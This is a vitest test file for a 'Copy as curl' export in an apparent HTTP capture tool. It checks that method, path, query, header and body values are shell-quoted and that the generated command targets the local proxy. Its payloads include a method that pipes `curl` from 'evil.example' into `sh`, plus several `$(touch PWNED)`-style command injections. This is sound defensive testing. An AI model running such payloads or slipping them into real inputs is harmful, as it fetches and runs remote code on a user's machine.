import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import type { CaptureDetail } from "@/lib/api/types";
import { METHOD_TOKEN, shellQuote, toCurl } from "./curl";

const base: CaptureDetail = {
  id: "18a2b3c4d5e6f708",
  time: "2026-12-10T10:15:02Z",
  route: "/api",
  method: "GET",
  host: "evil.example",
  path: "/api",
  status: 200,
  duration_ms: 1,
  req_size: 0,
  resp_size: 0,
  req_truncated: false,
  resp_truncated: false,
};

// The reviewer's payload: a method that is a valid token for Go's server but
// would run a pipe in a shell if left unquoted.
const EVIL_METHOD = "X`curl$IFS-s$IFS'evil.example'|sh`";

const hasSh = spawnSync("sh", ["-c", "exit 0"]).status === 0;

/** Runs the command with curl swapped for printf, in an empty directory. */
function runAsPrintf(cmd: string): { out: string; files: string[] } {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "curl-test-"));
  const script = cmd.replace(/^curl /m, "printf '[%s]\\n' ");
  const r = spawnSync("sh", ["-c", script], { cwd: dir, encoding: "utf8" });
  const files = fs.readdirSync(dir);
  fs.rmSync(dir, { recursive: true, force: true });
  return { out: r.stdout, files };
}

describe("Copy as curl quoting", () => {
  it("quotes every value, shell metacharacters included", () => {
    for (const v of ["a b", "$(id)", "`id`", "it's", "a\\nb", "*", "~", "a;b|c&d"]) {
      expect(shellQuote(v)).toMatch(/^'.*'$/s);
    }
    expect(shellQuote("it's")).toBe(`'it'\\''s'`);
  });

  it("accepts only RFC 7230 tokens as methods", () => {
    expect(METHOD_TOKEN.test("PATCH")).toBe(true);
    expect(METHOD_TOKEN.test("GET /x")).toBe(false);
    expect(METHOD_TOKEN.test("A\r\nB")).toBe(false);
    expect(METHOD_TOKEN.test("")).toBe(false);
  });

  it("quotes a token method that carries shell syntax", () => {
    const out = toCurl({ ...base, method: EVIL_METHOD });
    expect(out).toContain(`-X '${EVIL_METHOD.replace(/'/g, `'\\''`)}'`);
  });

  it("leaves out a method that is not a token, as a comment", () => {
    const out = toCurl({ ...base, method: "GET /x\n$(touch PWNED)" });
    expect(out).not.toMatch(/-X/);
    expect(out.split("\n").filter((l) => l.startsWith("#"))[0]).toContain("not a valid HTTP token");
    expect(out).not.toMatch(/^[^#].*touch/m);
  });

  it("targets the configured proxy, not the captured Host", () => {
    const out = toCurl({ ...base, host: "evil.example" }, "http://localhost:8080");
    expect(out).toContain("'http://localhost:8080/api'");
    expect(out).toContain("# captured Host: evil.example");
    expect(out).not.toMatch(/^curl.*evil\.example/m);
  });

  it.skipIf(!hasSh)("survives a real shell: no command runs, arguments arrive intact", () => {
    const c: CaptureDetail = {
      ...base,
      method: EVIL_METHOD,
      path: "/a$(touch PWNED)",
      query: "q=`touch PWNED2`",
      req_header: { "X-Evil": ["'; touch PWNED3; '"] },
      req_body: "$(touch PWNED4)",
    };
    const { out, files } = runAsPrintf(toCurl(c));
    expect(files).toEqual([]);
    expect(out).toContain(`[${EVIL_METHOD}]`);
    expect(out).toContain("[http://localhost:8080/a$(touch PWNED)?q=`touch PWNED2`]");
    expect(out).toContain("[X-Evil: '; touch PWNED3; ']");
    expect(out).toContain("[$(touch PWNED4)]");
  });
});
